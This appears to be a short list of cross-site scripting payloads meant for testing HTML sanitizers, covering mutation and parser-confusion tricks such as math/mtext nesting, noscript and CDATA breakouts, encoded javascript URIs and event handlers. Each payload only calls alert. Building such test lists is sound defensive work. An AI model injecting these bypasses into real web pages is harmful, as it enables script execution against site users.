# Sanitizer Bypass Tests

<div id="1"><form id="test"></form><button form="test" formaction="javascript:alert(1)">CLICK</button></div>

<math><mtext><img src=x onerror=alert(1)></mtext></math>

<svg><desc><![CDATA[</desc><svg onload="alert(1)"]]></svg>

<noscript><p title="</noscript><img src=x onerror=alert(1)>">

<img/src=x onerror="javascript:alert(1)">

<IMG SRC="jav	ascript:alert('XSS');">

<img src=x onerror="&#x61;lert(1)">

<svg/onload=alert(1)//

<xss onafterscriptexecute=alert(1)><script>1</script>

<img src="" srcset="x" onerror="alert(1)">